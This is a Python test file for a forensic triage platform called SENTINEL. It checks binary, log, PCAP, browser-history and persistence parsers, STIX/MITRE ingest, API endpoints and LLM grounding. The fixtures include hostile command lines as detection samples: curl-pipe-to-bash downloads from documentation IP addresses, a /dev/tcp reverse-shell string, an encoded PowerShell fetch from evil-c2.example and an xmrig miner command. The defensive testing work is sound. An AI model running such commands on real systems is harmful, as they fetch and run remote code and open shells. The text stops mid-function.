from __future__ import annotations

import io
import json
import os
import struct
import zipfile
from unittest.mock import patch

from fastapi.testclient import TestClient

from src.api import app
from src.db import case_manager
from src.kb import ingest_mitre, retriever
from src.parsers.archive_parser import parse_forensic_path
from src.parsers.enterprise_parser import parse_enterprise_logs
from src.parsers.sigma_scanner import scan_artifacts_with_sigma
from src.schema import ForensicArtifact, get_default_llm_model


def _build_synthetic_pe(payload_strings: bytes, high_entropy_blob: bytes) -> bytes:
    """Build a minimal valid PE32+ executable buffer with 1 high-entropy section and embedded strings."""
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)

    pe_sig = b"PE\x00\x00"
    # Machine=x86_64 (0x8664), Sections=1, TimeDateStamp=1700000000, OptSize=240, Chars=0x0022
    coff = struct.pack("<HHIIIHH", 0x8664, 1, 1700000000, 0, 0, 240, 0x0022)
    opt = bytearray(240)
    struct.pack_into("<H", opt, 0, 0x20B)  # PE32+

    raw_offset = 0x80 + 4 + 20 + 240 + 40
    section_data = high_entropy_blob + b"\x00" + payload_strings
    sec_hdr = struct.pack("<8sIIIIIIHHI", b".upx0\x00\x00\x00", len(section_data), 0x1000, len(section_data), raw_offset, 0, 0, 0, 0, 0xE0000020)
    return bytes(dos) + pe_sig + coff + bytes(opt) + sec_hdr + section_data


def test_binary_parser_pe_elf_and_suricata_osquery_parsers(tmp_path):
    # 1. PE32+ high-entropy + suspicious Windows APIs + URL IOC
    pe_bytes = _build_synthetic_pe(
        b"VirtualAllocEx WriteProcessMemory CreateRemoteThread https://198.51.100.88/beacon",
        bytes((i * 73 + 19) % 256 for i in range(4096)),
    )
    pe_path = tmp_path / "dropper.exe"
    pe_path.write_bytes(pe_bytes)
    pe_arts = parse_forensic_path(str(pe_path))
    assert any(a.source_type == "BINARY_PE" for a in pe_arts)
    pe_main = next(a for a in pe_arts if a.source_type == "BINARY_PE")
    assert "x86_64" in pe_main.details
    assert "Signed=False" in pe_main.details
    assert "SuspiciousAPIs=" in pe_main.details
    assert pe_main.ioc_detected is not None

    # 2. ELF64 binary with unix injection markers
    elf_hdr = bytearray(64)
    elf_hdr[0:4] = b"\x7fELF"
    elf_hdr[4] = 2  # 64-bit
    elf_hdr[5] = 1  # little-endian
    struct.pack_into("<HH", elf_hdr, 16, 2, 0x3E)  # EXEC, x86_64
    struct.pack_into("<H", elf_hdr, 60, 0)  # stripped
    elf_path = tmp_path / "implant.elf"
    elf_path.write_bytes(bytes(elf_hdr) + b"\x00ptrace\x00LD_PRELOAD\x00/dev/tcp/203.0.113.55/4444\x00")
    elf_arts = parse_forensic_path(str(elf_path))
    assert any(a.source_type == "BINARY_ELF" and "ELF64/EXEC" in a.details for a in elf_arts)

    # 3. Suricata EVE JSON & osquery logs + Sigma matching
    eve_path = tmp_path / "suricata_osquery.jsonl"
    eve_path.write_text(
        "\n".join([
            json.dumps({
                "timestamp": "2026-08-19T12:00:00Z",
                "event_type": "alert",
                "src_ip": "10.0.1.15",
                "dest_ip": "198.51.100.88",
                "dest_port": 4444,
                "proto": "TCP",
                "alert": {"signature": "ET MALWARE Cobalt Strike Beacon", "category": "A Network Trojan", "severity": 1},
            }),
            json.dumps({
                "name": "suspicious_tmp_proc",
                "hostIdentifier": "WEB-PROD-01",
                "calendarTime": "2026-08-19T12:01:00Z",
                "action": "added",
                "columns": {"path": "/dev/shm/xmrig", "cmdline": "/dev/shm/xmrig --coin xmr", "username": "www-data"},
            }),
        ])
    )
    ent_arts = parse_enterprise_logs(str(eve_path))
    assert {a.source_type for a in ent_arts} == {"SURICATA_ALERT", "OSQUERY_EVENT"}
    sigma_hits = scan_artifacts_with_sigma(pe_arts + ent_arts)
    assert len(sigma_hits) >= 2


def test_ioc_pivot_prometheus_sarif_kb_ingest_and_mcp_http(tmp_path):
    test_db = str(tmp_path / "ext.db")
    chroma_dir = str(tmp_path / "chroma_ext")
    stix_bundle = {
        "type": "bundle",
        "objects": [
            {
                "type": "attack-pattern",
                "id": "attack-pattern--test-1059",
                "name": "PowerShell Execution",
                "description": "Adversaries may abuse PowerShell commands.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "T1059.001"}],
            },
            {
                "type": "intrusion-set",
                "id": "intrusion-set--test-g0016",
                "name": "APT29",
                "description": "Threat group attributed to foreign intelligence.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "G0016"}],
            },
        ],
    }

    with patch.object(case_manager, "DB_PATH", test_db), \
         patch.object(ingest_mitre, "CHROMA_DB_PATH", chroma_dir), \
         patch.object(retriever, "CHROMA_DB_PATH", chroma_dir):
        case_manager.init_db()
        retriever.clear_mitre_cache()

        c1 = case_manager.create_case("llama3.1")
        case_manager.update_case(c1, {
            "artifacts": [
                ForensicArtifact(
                    timestamp="2026-08-19T10:00:00Z",
                    source_type="SURICATA_ALERT",
                    host="WKSTN-1",
                    user="alice",
                    details="Suricata Alert [sev=1] C2 beacon MITRE: T1059.001",
                    ioc_detected="203.0.113.99",
                )
            ],
            "report": "Matched 203.0.113.99 and T1059.001",
        })
        c2 = case_manager.create_case("llama3.1")
        case_manager.update_case(c2, {
            "artifacts": [
                ForensicArtifact(
                    timestamp="2026-08-19T11:00:00Z",
                    source_type="SIGMA_MATCH",
                    host="WKSTN-2",
                    user="bob",
                    details="Matched Cobalt Strike IOC 203.0.113.99",
                    ioc_detected="203.0.113.99",
                )
            ],
            "report": "Lateral pivot from 203.0.113.99",
        })

        client = TestClient(app)

        # 1. Cross-case IOC pivot search
        piv = client.get("/api/v1/iocs/search", params={"q": "203.0.113.99"})
        assert piv.status_code == 200
        pdata = piv.json()
        assert pdata["total_cases_matched"] == 2
        assert pdata["total_artifact_hits"] == 2

        # 2. SARIF 2.1.0 endpoint + Custody ZIP includes findings.sarif
        sarif_resp = client.get(f"/api/v1/cases/{c1}/sarif")
        assert sarif_resp.status_code == 200
        sarif = sarif_resp.json()
        assert sarif["version"] == "2.1.0"
        assert len(sarif["runs"][0]["results"]) >= 1

        zip_resp = client.get(f"/api/v1/cases/{c1}/export-zip")
        assert zip_resp.status_code == 200
        with zipfile.ZipFile(io.BytesIO(zip_resp.content), "r") as zf:
            assert "findings.sarif" in zf.namelist()
            assert "findings.sarif" in zf.read("MANIFEST.sha256").decode("utf-8")

        # 3. Air-gapped STIX KB ingest + status
        kb_up = client.post(
            "/api/v1/kb/ingest",
            files={"file": ("stix_bundle.json", io.BytesIO(json.dumps(stix_bundle).encode("utf-8")), "application/json")},
        )
        assert kb_up.status_code == 200
        assert kb_up.json()["indexed_count"] == 2
        kb_st = client.get("/api/v1/kb/status")
        assert kb_st.status_code == 200
        assert kb_st.json()["total_documents"] == 2
        assert kb_st.json()["categories"]["group"] == 1

        # 4. Prometheus /metrics endpoint
        metrics_resp = client.get("/metrics")
        assert metrics_resp.status_code == 200
        assert "sentinel_cases_total" in metrics_resp.text
        assert "sentinel_sigma_rules_loaded" in metrics_resp.text
        assert "sentinel_kb_documents_total 2" in metrics_resp.text

        # 5. Expanded MCP HTTP endpoint (12 tools + category lookup + IOC search + case diff)
        tools_res = client.post("/api/v1/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
        assert tools_res.status_code == 200
        tool_names = {t["name"] for t in tools_res.json()["result"]["tools"]}
        assert {"search_iocs_across_cases", "compare_forensic_cases", "get_live_telemetry", "lookup_mitre_attack"}.issubset(tool_names)

        call_piv = client.post(
            "/api/v1/mcp",
            json={"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "search_iocs_across_cases", "arguments": {"query": "203.0.113.99"}}},
        )
        assert call_piv.status_code == 200
        piv_out = json.loads(call_piv.json()["result"]["content"][0]["text"])
        assert piv_out["total_cases_matched"] == 2

        call_cmp = client.post(
            "/api/v1/mcp",
            json={"jsonrpc": "2.0", "id": 21, "method": "tools/call", "params": {"name": "compare_forensic_cases", "arguments": {"base_case_id": c1, "target_case_id": c2}}},
        )
        assert call_cmp.status_code == 200
        assert json.loads(call_cmp.json()["result"]["content"][0]["text"])["base_count"] == 1

        call_mitre = client.post(
            "/api/v1/mcp",
            json={"jsonrpc": "2.0", "id": 22, "method": "tools/call", "params": {"name": "lookup_mitre_attack", "arguments": {"query": "espionage", "category": "group"}}},
        )
        assert call_mitre.status_code == 200
        assert "[GROUP] ID: G0016" in call_mitre.json()["result"]["content"][0]["text"]

        res_kb = client.post(
            "/api/v1/mcp",
            json={"jsonrpc": "2.0", "id": 3, "method": "resources/read", "params": {"uri": "sentinel://kb/status"}},
        )
        assert res_kb.status_code == 200
        assert json.loads(res_kb.json()["result"]["contents"][0]["text"])["total_documents"] == 2

        # 6. ATT&CK Navigator v4.5 layer export & ZIP verification + Cross-Case Analytics
        nav_resp = client.get(f"/api/v1/cases/{c1}/attack-layer")
        assert nav_resp.status_code == 200
        nav = nav_resp.json()
        assert nav["versions"]["navigator"] == "4.5" and nav["domain"] == "enterprise-attack"
        assert any(t["techniqueID"] == "T1059.001" for t in nav["techniques"])

        zip_resp2 = client.get(f"/api/v1/cases/{c1}/export-zip")
        with zipfile.ZipFile(io.BytesIO(zip_resp2.content), "r") as zf2:
            assert "attack_navigator_layer.json" in zf2.namelist()
            assert "attack_navigator_layer.json" in zf2.read("MANIFEST.sha256").decode("utf-8")

        ana = client.get("/api/v1/cases/analytics")
        assert ana.status_code == 200
        adata = ana.json()
        assert adata["total_cases"] == 2 and adata["top_iocs"][0]["ioc"] == "203.0.113.99"

        # 7. Schedule Pause/Resume + Webhook alert notification + Governance export/import
        wdir = tmp_path / "sched_wdir"
        wdir.mkdir()
        (wdir / "alert.exe").write_bytes(_build_synthetic_pe(b"VirtualAllocEx CreateRemoteThread https://198.51.100.88/c2", bytes((i * 53) % 256 for i in range(2048))))
        sc = client.post(
            "/api/v1/schedules",
            json={
                "name": "Alerting Watch",
                "target_type": "watch_folder",
                "interval_minutes": 10,
                "watch_dir": str(wdir),
                "auto_investigate": False,
                "webhook_url": "https://hooks.slack.com/services/T000/B000/XXXX",
                "webhook_format": "slack",
            },
        )
        assert sc.status_code == 200 and sc.json()["enabled"] is True
        sid = sc.json()["id"]
        paused = client.patch(f"/api/v1/schedules/{sid}", json={"enabled": False})
        assert paused.status_code == 200 and paused.json()["enabled"] is False
        resumed = client.patch(f"/api/v1/schedules/{sid}", json={"enabled": True})
        assert resumed.status_code == 200 and resumed.json()["enabled"] is True

        with patch("src.reporting.soar_dispatcher.requests.post", return_value=type("R", (), {"status_code": 200, "text": "ok"})()) as mock_wh:
            run_s = client.post(f"/api/v1/schedules/{sid}/run")
            assert run_s.status_code == 200 and run_s.json()["sigma_hits"] >= 1
            assert "Alert pushed" in run_s.json()["last_status"] and mock_wh.call_count == 1
        assert client.delete(f"/api/v1/schedules/{sid}").status_code == 200

        custom_sigma_dir = str(tmp_path / "custom_sigma")
        custom_yara_dir = str(tmp_path / "custom_yara")
        os.makedirs(custom_sigma_dir, exist_ok=True)
        os.makedirs(custom_yara_dir, exist_ok=True)
        with patch("src.api.get_custom_rules_dir", side_effect=lambda k: custom_sigma_dir if k == "sigma" else custom_yara_dir), \
             patch("src.schema.get_custom_rules_dir", side_effect=lambda k: custom_sigma_dir if k == "sigma" else custom_yara_dir):
            exp_gov = client.get("/api/v1/governance/export")
            assert exp_gov.status_code == 200
            bundle = exp_gov.json()
            assert bundle["schema"] == "sentinel-governance-v1"
            bundle["custom_rules"] = [{
                "rule_type": "sigma",
                "filename": "portable_rule.yml",
                "content": "title: Portable Rule\nstatus: experimental\ndetection:\n    selection:\n        Details|contains: 'beacon'\n    condition: selection\n",
            }]
            bundle["allowlist_entries"] = [{"pattern": "10.99.99.1", "kind": "ip", "note": "Scanner"}]
            imp_gov = client.post("/api/v1/governance/import", json=bundle)
            assert imp_gov.status_code == 200
            assert imp_gov.json()["rules_imported"] == 1 and imp_gov.json()["allowlist_imported"] == 1
            assert os.path.isfile(os.path.join(custom_sigma_dir, "portable_rule.yml"))


def test_pcap_dropper_ja3s_stix_graph_reanalyze_enrich_ssh_batch_and_backup(tmp_path):
    from scapy.all import IP, Raw, TCP, wrpcap
    from scripts import sentinel_backup
    from src.enrichment import threat_intel
    from src.parsers.pcap_parser import parse_pcap
    from src.reporting.stix_exporter import generate_stix_bundle

    # 1. PCAP HTTP PE dropper + TLS ServerHello JA3S
    pe_http_body = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x40) + b"PE\x00\x00" + b"\x00" * 32
    http_pkt = IP(src="198.51.100.77", dst="10.0.1.5") / TCP(sport=80, dport=51515) / Raw(load=b"HTTP/1.1 200 OK\r\n\r\n" + pe_http_body)

    # TLS ServerHello: type=0x16, tls1.2=0x0303, len, hs=0x02, hs_len(3), ver=0x0303, random(32), sess_len=0, cipher=0xC02F, comp=0x00, ext_len=4, ext 0xff01 len=0
    sh_body = struct.pack("!H", 0x0303) + b"\x11" * 32 + b"\x00" + struct.pack("!HB", 0xC02F, 0) + struct.pack("!HHH", 4, 0xFF01, 0)
    hs = struct.pack("!B", 0x02) + len(sh_body).to_bytes(3, "big") + sh_body
    tls_rec = struct.pack("!BHH", 0x16, 0x0303, len(hs)) + hs
    tls_pkt = IP(src="198.51.100.77", dst="10.0.1.5") / TCP(sport=443, dport=51516) / Raw(load=tls_rec)

    pcap_p = tmp_path / "drop_and_ja3s.pcap"
    wrpcap(str(pcap_p), [http_pkt, tls_pkt])
    pcap_arts = parse_pcap(str(pcap_p))
    assert any(a.source_type == "PCAP_PAYLOAD_DROP" and "PE_EXECUTABLE" in a.details for a in pcap_arts)
    assert any(a.source_type == "PCAP_TLS_JA3S" and "JA3S:" in a.details for a in pcap_arts)

    # 2. STIX 2.1 attack-pattern + indicates relationship graph
    stix_str = generate_stix_bundle(
        [
            ForensicArtifact(
                timestamp="2026-08-19T12:00:00Z",
                source_type="SIGMA_MATCH",
                host="WKSTN-1",
                details="Detected encoded PowerShell (MITRE: T1059.001)",
                ioc_detected="198.51.100.77",
            )
        ],
        "Execution via T1059.001",
    )
    stix_obj = json.loads(stix_str)
    types_in_stix = {o["type"] for o in stix_obj["objects"]}
    assert {"report", "indicator", "attack-pattern", "relationship"}.issubset(types_in_stix)

    # 3. Archived case Re-Enrich, Re-Analyze, Multi-Host SSH Batch, & WAL Backup/Restore
    data_dir = tmp_path / "data"
    custom_dir = data_dir / "custom_rules" / "sigma"
    custom_dir.mkdir(parents=True)
    (custom_dir / "demo.yml").write_text("title: Demo\n")
    test_db = str(data_dir / "sentinel.db")

    with patch.object(case_manager, "DB_PATH", test_db):
        case_manager.init_db()
        threat_intel.init_intel_tables()
        threat_intel.import_offline_feed("TestFeed", "203.0.113.99,C2_Server,95", fmt="csv")

        cid = case_manager.create_case("llama3.1")
        case_manager.update_case(cid, {
            "artifacts": [
                ForensicArtifact(
                    timestamp="2026-08-19T10:00:00Z",
                    source_type="PCAP_C2_BEACON",
                    host="WKSTN-1",
                    details="Beacon to 203.0.113.99",
                    ioc_detected="203.0.113.99",
                )
            ],
            "report": "Fast Triage only",
        })
        client = TestClient(app)

        enr = client.post(f"/api/v1/cases/{cid}/enrich", json={})
        assert enr.status_code == 200 and enr.json()["enriched_count"] >= 1
        assert enr.json()["threat_intel"]["203.0.113.99"]["offline_feeds"][0]["feed_name"] == "TestFeed"

        with patch("src.api._enqueue_analysis") as mock_q:
            rea = client.post(f"/api/v1/cases/{cid}/reanalyze", json={"llm_model": "llama3.1"})
            assert rea.status_code == 200
            assert rea.json()["source_case_id"] == cid and mock_q.call_count == 1
            assert mock_q.call_args.kwargs.get("fast_mode") is False

        def fake_ssh_one(host: str, **kwargs):
            return {
                "target_host": host,
                "remote_os": "Linux",
                "hostname": host,
                "collected_at": "2026-08-19T12:00:00Z",
                "artifacts": [
                    ForensicArtifact(timestamp="2026-08-19T12:00:00Z", source_type="HOST_PROCESS", host=host, user="root", details="PID 1 init"),
                ],
                "sources": {"processes": 1, "network_sockets": 0, "auth_security_logs": 0, "sigma_matches": 0},
                "warnings": [],
            }

        with patch("src.collectors.ssh_collector.collect_remote_ssh_telemetry", side_effect=fake_ssh_one):
            batch_r = client.post(
                "/api/v1/collect/ssh/batch",
                json={"hosts": ["web-01", "web-02"], "username": "ubuntu", "password": "pw", "auto_investigate": False},
            )
            assert batch_r.status_code == 200
            bdata = batch_r.json()
            assert bdata["artifacts_count"] == 2 and len(bdata["host_results"]) == 2

        bkp_zip = tmp_path / "bkp.zip"
        bres = sentinel_backup.create_backup(data_dir=str(data_dir), out_zip=str(bkp_zip))
        assert bkp_zip.is_file() and bres["files_archived"] >= 2

        restored_dir = tmp_path / "restored_data"
        rres = sentinel_backup.restore_backup(in_zip=str(bkp_zip), data_dir=str(restored_dir))
        assert rres["verified"] is True and (restored_dir / "sentinel.db").is_file()
        assert (restored_dir / "custom_rules" / "sigma" / "demo.yml").is_file()


def test_kb_search_persistent_copilot_and_hmac_webhook(tmp_path):
    from scripts import sentinel_forwarder
    from src.collectors import live_ingest

    test_db = str(tmp_path / "kb_copilot_hmac.db")
    chroma_dir = str(tmp_path / "chroma_kb_search")
    stix_bundle = {
        "type": "bundle",
        "objects": [
            {
                "type": "intrusion-set",
                "id": "intrusion-set--apt29-s",
                "name": "APT29",
                "description": "Espionage actor compromising cloud tokens.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "G0016"}],
            },
            {
                "type": "course-of-action",
                "id": "course-of-action--mfa",
                "name": "Multi-factor Authentication",
                "description": "Require phishing-resistant MFA to mitigate credential theft.",
                "external_references": [{"source_name": "mitre-attack", "external_id": "M1032"}],
            },
        ],
    }

    with patch.object(case_manager, "DB_PATH", test_db), \
         patch.object(ingest_mitre, "CHROMA_DB_PATH", chroma_dir), \
         patch.object(retriever, "CHROMA_DB_PATH", chroma_dir):
        case_manager.init_db()
        live_ingest.init_live_tables()
        retriever.clear_mitre_cache()
        assert ingest_mitre.ingest_stix_bundle(stix_bundle, db_path=chroma_dir) == 2

        cid = case_manager.create_case("llama3.1")
        case_manager.update_case(cid, {
            "artifacts": [
                ForensicArtifact(timestamp="2026-08-19T10:00:00Z", source_type="EVTX_4625", host="DC-1", user="admin", details="Failed logon T1110")
            ],
            "report": "Password spray attempt",
        })
        client = TestClient(app)

        # 1. Interactive KB Search API
        kb_q = client.get("/api/v1/kb/search", params={"q": "espionage cloud tokens", "category": "group", "top_k": 2})
        assert kb_q.status_code == 200
        kb_matches = kb_q.json()["matches"]
        assert kb_matches and kb_matches[0]["technique_id"] == "G0016"

        # 2. Persistent Copilot Turn in SQLite + Custody ZIP export
        mock_ans = {"case_id": cid, "llm_model": "llama3.1", "question": "Who attacked DC-1?", "answer": "Failed logon against admin.", "referenced_artifacts": 1}
        with patch("src.api.answer_case_question", return_value=mock_ans):
            ask_r = client.post(f"/api/v1/cases/{cid}/ask", json={"question": "Who attacked DC-1?"})
            assert ask_r.status_code == 200

        fetched = client.get(f"/api/v1/cases/{cid}").json()
        assert len(fetched["copilot_history"]) == 1
        assert fetched["copilot_history"][0]["question"] == "Who attacked DC-1?"

        z_r = client.get(f"/api/v1/cases/{cid}/export-zip")
        assert z_r.status_code == 200
        with zipfile.ZipFile(io.BytesIO(z_r.content), "r") as zf:
            triage_json = json.loads(zf.read("triage_notes.json").decode("utf-8"))
            assert len(triage_json["copilot_history"]) == 1
            assert "Ask SENTINEL Copilot Transcript" in zf.read("report.html").decode("utf-8")

        # 3. HMAC-SHA256 webhook verification with SENTINEL_WEBHOOK_SECRET
        raw_payload = json.dumps({"events": [{"host": "h1", "source": "sshd", "message": "Accepted publickey"}]}).encode("utf-8")
        with patch.dict(os.environ, {"SENTINEL_WEBHOOK_SECRET": "top-secret-hmac"}):
            bad1 = client.post("/api/v1/ingest/webhook", content=raw_payload, headers={"Content-Type": "application/json"})
            assert bad1.status_code == 401
            bad2 = client.post(
                "/api/v1/ingest/webhook",
                content=raw_payload,
                headers={"Content-Type": "application/json", "X-Sentinel-Signature": "sha256=deadbeef"},
            )
            assert bad2.status_code == 401
            good_sig = sentinel_forwarder.sign_webhook_payload(raw_payload, "top-secret-hmac")
            ok_r = client.post(
                "/api/v1/ingest/webhook",
                content=raw_payload,
                headers={"Content-Type": "application/json", "X-Sentinel-Signature": good_sig},
            )
            assert ok_r.status_code == 200 and ok_r.json()["ingested_events"] == 1


def test_default_qwen35_model_fallback_and_mac_tuning(tmp_path):
    """Verify configurable qwen3.5:9b defaults, Mac memory tuning, and legacy model fallback."""
    from src.agent import nodes

    with patch.dict(os.environ, {}, clear=False):
        os.environ.pop("SENTINEL_DEFAULT_MODEL", None)
        assert get_default_llm_model() == "qwen3.5:9b"

    with patch.dict(os.environ, {"SENTINEL_DEFAULT_MODEL": "qwen3.5:4b"}):
        assert get_default_llm_model() == "qwen3.5:4b"

    captured: list[dict[str, object]] = []

    class _MockChatClass:
        model_fields = {"model": None, "base_url": None, "keep_alive": None, "num_ctx": None, "reasoning": None}

        def __init__(self, **kwargs):
            captured.append(kwargs)

    with patch.object(nodes, "ChatOllama", _MockChatClass), \
         patch.object(nodes, "_fetch_ollama_model_names", return_value=["qwen3.5:9b"]):
        # Default invocation disables Qwen3 thinking traces and sets 2m keep_alive + 8192 ctx
        nodes.get_llm({})
        assert captured[-1]["model"] == "qwen3.5:9b"
        assert captured[-1]["keep_alive"] == "2m"
        assert captured[-1]["num_ctx"] == 8192
        assert captured[-1]["reasoning"] is False

        # Legacy archived case requesting removed llama3.1 automatically falls back to qwen3.5:9b
        nodes.get_llm({"llm_model": "llama3.1"})
        assert captured[-1]["model"] == "qwen3.5:9b"
        assert captured[-1]["reasoning"] is False

        # Explicit env overrides apply cleanly
        with patch.dict(os.environ, {
            "SENTINEL_OLLAMA_KEEP_ALIVE": "0",
            "SENTINEL_OLLAMA_NUM_CTX": "4096",
            "SENTINEL_OLLAMA_REASONING": "1",
        }):
            nodes.get_llm({"llm_model": "qwen3.5:9b"})
            assert captured[-1]["keep_alive"] == 0
            assert captured[-1]["num_ctx"] == 4096
            assert captured[-1]["reasoning"] is True

    test_db = str(tmp_path / "sys_status.db")
    with patch.object(case_manager, "DB_PATH", test_db), \
         patch("src.api._check_ollama_status", return_value=("http://localhost:11434", True, ["qwen3.5:9b"])):
        case_manager.init_db()
        client = TestClient(app)
        st = client.get("/api/v1/system/status")
        assert st.status_code == 200
        body = st.json()
        assert body["default_model"] == "qwen3.5:9b"
        assert body["ollama_keep_alive"] == "2m"
        assert body["ollama_num_ctx"] == 8192
        assert body["ollama_reasoning"] is False


def test_narrative_grounding_flags_hallucinated_iocs():
    """Verify post-LLM grounding verifier validates cited IPs/hashes and flags hallucinations."""
    from src.agent import nodes

    real_art = ForensicArtifact(
        timestamp="2026-10-12T00:00:00Z",
        source_type="PCAP_C2_BEACON",
        host="10.0.0.15",
        details="Outbound beacon to 198.51.100.44 hash a3f1b2c3d4e5f60718293a4b5c6d7e8f",
        ioc_detected="198.51.100.44",
    )

    clean_out = nodes.reporter_node({
        "artifacts": [real_art],
        "endpoint_summary": "Host 10.0.0.15 triggered beacon.",
        "network_summary": "C2 server 198.51.100.44 with payload a3f1b2c3d4e5f60718293a4b5c6d7e8f.",
        "memory_summary": "",
        "email_summary": "",
        "timeline": "10.0.0.15 connected to 198.51.100.44.",
    })
    g_clean = nodes.verify_narrative_grounding({
        "artifacts": [real_art],
        "network_summary": "198.51.100.44",
        "timeline": "10.0.0.15 -> 198.51.100.44",
    })
    assert g_clean["status"] == "VERIFIED"
    assert g_clean["grounding_score"] == 1.0
    assert "**VERIFIED**" in clean_out["report"]

    hallucinated_state = {
        "artifacts": [real_art],
        "endpoint_summary": "Lateral move to 203.0.113.249.",
        "network_summary": "Dropper deadbeefdeadbeefdeadbeefdeadbeef.",
        "memory_summary": "",
        "email_summary": "",
        "timeline": "Host 10.0.0.15 hit 203.0.113.249.",
    }
    g_bad = nodes.verify_narrative_grounding(hallucinated_state)
    assert g_bad["status"] == "UNGROUNDED_CLAIMS_DETECTED"
    assert "203.0.113.249" in g_bad["ungrounded_claims"]
    assert "deadbeefdeadbeefdeadbeefdeadbeef" in g_bad["ungrounded_claims"]
    assert "10.0.0.15" in g_bad["grounded_claims"]
    rep_bad = nodes.reporter_node(hallucinated_state)
    assert "UNGROUNDED CLAIMS DETECTED" in rep_bad["report"]
    assert "203.0.113.249" in rep_bad["report"]


def test_memory_yara_persistence_and_shell_browser_history_parsers(tmp_path):
    """Verify memory YARA scan, host persistence parsing, shell history, and Chrome/Firefox SQLite history."""
    import sqlite3
    from src.collectors.host_scraper import parse_persistence_text
    from src.parsers.mem_parser import parse_memory

    # 1. Memory YARA scan when dump contains encoded/suspicious signatures
    mem_fp = tmp_path / "infected.raw"
    mem_fp.write_bytes(b"\x00" * 64 + b"powershell -enc VirtualAlloc CreateRemoteThread http://evil-c2.example/bin")
    with patch("src.parsers.mem_parser.run_volatility", return_value=[]):
        mem_arts = parse_memory(str(mem_fp))
    assert any(a.source_type == "YARA_MATCH" and a.host == "MEMORY_IMAGE" for a in mem_arts)

    # 2. Persistence entry parser
    pers_arts = parse_persistence_text(
        "/etc/cron.d/backdoor: * * * * * root curl http://198.51.100.77/payload.sh | bash\n"
        "/Library/LaunchAgents/com.apple.normal.plist: Program=/usr/libexec/helper\n",
        hostname="macbook-sec",
        mitre_id="T1053.003",
    )
    assert len(pers_arts) == 2
    assert pers_arts[0].source_type == "HOST_PERSISTENCE"
    assert pers_arts[0].ioc_detected == "198.51.100.77"

    # 3. Shell history (.zsh_history extended + .bash_history)
    zsh_fp = tmp_path / "analyst.zsh_history"
    zsh_fp.write_text(
        ": 1700000000:0;ls -la /tmp\n"
        ": 1700000120:0;curl -s http://203.0.113.55/dropper.sh | bash\n"
    )
    zsh_arts = parse_forensic_path(str(zsh_fp))
    assert len(zsh_arts) == 2
    assert zsh_arts[0].source_type == "HOST_SHELL_HISTORY"
    assert zsh_arts[0].ioc_detected == "http://203.0.113.55/dropper.sh"

    # 4. Chromium SQLite History (urls + downloads) + Firefox places.sqlite
    chrome_db = tmp_path / "chrome_history.sqlite"
    conn = sqlite3.connect(str(chrome_db))
    conn.execute("CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER)")
    conn.execute("CREATE TABLE downloads (id INTEGER PRIMARY KEY, target_path TEXT, tab_url TEXT, start_time INTEGER)")
    webkit_ts = int((1700000200 + 11644473600) * 1_000_000)
    conn.execute("INSERT INTO urls VALUES (1, 'http://198.51.100.99/login-verify', 'Login', 3, ?)", (webkit_ts,))
    conn.execute("INSERT INTO downloads VALUES (1, '/Users/victim/Downloads/update.exe', 'http://198.51.100.99/update.exe', ?)", (webkit_ts,))
    conn.commit()
    conn.close()

    br_arts = parse_forensic_path(str(chrome_db))
    assert any(a.source_type == "BROWSER_HISTORY" and a.ioc_detected == "http://198.51.100.99/login-verify" for a in br_arts)
    assert any(a.source_type == "BROWSER_DOWNLOAD" and "update.exe" in (a.ioc_detected or "") for a in br_arts)

    ff_db = tmp_path / "places.sqlite"
    fconn = sqlite3.connect(str(ff_db))
    fconn.execute("CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_date INTEGER)")
    fconn.execute("INSERT INTO moz_places VALUES (1, 'https://evil.example/payload.sh', 'Payload', 1, ?)", (1700000300 * 1_000_000,))
    fconn.commit()
    fconn.close()
    ff_arts = parse_forensic_path(str(ff_db))
    assert any(a.source_type == "BROWSER_HISTORY" and "payload.sh" in (a.ioc_detected or "") for a in ff_arts)


def test_attack_graph_multi_hop_chains_and_centrality():
    """Verify betweenness centrality pivot hubs and cross-host lateral movement chains."""
    from src.reporting.graph_analytics import compute_attack_graph_metrics

    arts = [
        ForensicArtifact(timestamp="2026-10-12T00:00:00Z", source_type="EVTX_4688", host="WS-01", user="alice", details="ps", ioc_detected="185.220.101.5"),
        ForensicArtifact(timestamp="2026-10-12T00:01:00Z", source_type="PCAP_C2_BEACON", host="WS-01", user="alice", details="c2", ioc_detected="evil-c2.example"),
        ForensicArtifact(timestamp="2026-10-12T00:02:00Z", source_type="EVTX_4624", host="DC-01", user="alice", details="lateral", ioc_detected="185.220.101.5"),
    ]
    gm = compute_attack_graph_metrics(arts)
    assert gm["node_count"] >= 5
    pivot_labels = [p["label"] for p in gm["top_pivots"]]
    assert "alice" in pivot_labels or "185.220.101.5" in pivot_labels
    kinds = {c["kind"] for c in gm["attack_chains"]}
    assert "Host->User->IOC" in kinds
    assert "Cross-Host Pivot" in kinds or "Lateral Pivot" in kinds


def test_synthesize_sigma_rule_from_finding_endpoint(tmp_path):
    """Verify one-click Sigma rule synthesis matches source artifact cleanly."""
    from src.parsers.sigma_scanner import evaluate_artifact_against_sigma
    import yaml

    client = TestClient(app)
    with patch.dict(os.environ, {"SENTINEL_CUSTOM_RULES_DIR": str(tmp_path / "custom_rules")}):
        resp = client.post(
            "/api/v1/rules/synthesize",
            json={
                "indicator": "198.51.100.77",
                "source_type": "PCAP_C2_BEACON",
                "details": "Periodic C2 beacon to 198.51.100.77 (MITRE: T1071.001)",
                "save": True,
            },
        )
        assert resp.status_code == 200
        body = resp.json()
        assert body["saved"] is True
        assert body["filename"].endswith(".yml")
        doc = yaml.safe_load(body["content"])
        art = ForensicArtifact(
            timestamp="2026-10-12T00:00:00Z",
            source_type="PCAP_C2_BEACON",
            details="Periodic C2 beacon to 198.51.100.77",
            ioc_detected="198.51.100.77",
        )
        hits = evaluate_artifact_against_sigma(art, [doc])
        assert len(hits) == 1


def test_ingest_sha256_tracking_and_hmac_signed_custody_manifest(tmp_path):
    """Verify upload SHA-256 custody tracking and HMAC-SHA256 signed MANIFEST.sig in custody ZIP."""
    import hashlib
    import hmac as _hmac

